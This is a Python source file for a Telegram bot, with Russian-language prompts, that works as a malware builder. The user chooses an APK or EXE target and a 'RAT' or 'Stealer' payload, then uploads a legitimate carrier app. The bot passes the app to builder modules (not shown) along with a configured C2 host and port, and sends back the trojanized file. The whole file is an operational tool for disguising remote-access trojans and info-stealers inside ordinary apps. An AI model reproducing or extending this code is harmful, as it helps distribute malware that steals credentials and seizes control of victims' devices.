import asyncio, logging, os, shutil, tempfile

from aiogram import Bot, Dispatcher, F
from aiogram.types import (CallbackQuery, FSInputFile, InlineKeyboardButton,
                           InlineKeyboardMarkup, Message)
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup
from aiogram.fsm.storage.memory import MemoryStorage

import config
from builders.apk import build_apk
from builders.exe import build_exe

logging.basicConfig(level=logging.INFO)
bot = Bot(config.BOT_TOKEN)
dp = Dispatcher(storage=MemoryStorage())


class S(StatesGroup):
    platform = State()
    payload = State()
    carrier = State()


def main_kb():
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="APK", callback_data="plat:apk"),
         InlineKeyboardButton(text="EXE", callback_data="plat:exe")],
    ])


def pay_kb(platform):
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="RAT", callback_data=f"pay:{platform}:rat"),
         InlineKeyboardButton(text="Stealer", callback_data=f"pay:{platform}:stealer")],
        [InlineKeyboardButton(text="Отмена", callback_data="cancel")],
    ])


def authorized(m: Message) -> bool:
    return not config.ALLOWED or m.from_user.id in config.ALLOWED


@dp.message(F.text == "/start")
async def start(m: Message, state: FSMContext):
    if not authorized(m):
        return await m.answer("Доступ запрещён.")
    await state.set_state(S.platform)
    await m.answer("Платформа:", reply_markup=main_kb())


@dp.callback_query(F.data == "cancel")
async def cancel(cb: CallbackQuery, state: FSMContext):
    await state.clear()
    await cb.message.edit_text("Отменено.")
    await cb.answer()


@dp.callback_query(F.data.startswith("plat:"))
async def on_platform(cb: CallbackQuery, state: FSMContext):
    platform = cb.data.split(":")[1]
    await state.update_data(platform=platform)
    await state.set_state(S.payload)
    await cb.message.edit_text("Payload:", reply_markup=pay_kb(platform))
    await cb.answer()


@dp.callback_query(F.data.startswith("pay:"))
async def on_payload(cb: CallbackQuery, state: FSMContext):
    _, platform, payload = cb.data.split(":")
    await state.update_data(payload=payload)
    await state.set_state(S.carrier)
    ext = "APK" if platform == "apk" else "EXE"
    await cb.message.edit_text(f"Загрузи carrier .{ext.lower()}")
    await cb.answer()


@dp.message(S.carrier, F.document)
async def on_carrier(m: Message, state: FSMContext):
    if not authorized(m):
        return await m.answer("Доступ запрещён.")
    data = await state.get_data()
    platform, payload = data["platform"], data["payload"]

    workdir = tempfile.mkdtemp(prefix="build_")
    try:
        carrier = os.path.join(workdir, "carrier." + ("apk" if platform == "apk" else "exe"))
        file = await bot.get_file(m.document.file_id)
        await bot.download_file(file.file_path, carrier)

        await state.clear()
        await m.answer("Сборка...")

        if platform == "apk":
            result = await asyncio.to_thread(
                build_apk, carrier, payload, config.C2_HOST, config.C2_PORT, workdir)
        else:
            result = await asyncio.to_thread(
                build_exe, carrier, payload, config.C2_HOST, config.C2_PORT, workdir)

        await m.answer_document(FSInputFile(result))
    except Exception as e:
        logging.exception("build failed")
        await m.answer(f"Ошибка: {e}")
    finally:
        shutil.rmtree(workdir, ignore_errors=True)


async def main():
    await dp.start_polling(bot)


if __name__ == "__main__":
    asyncio.run(main())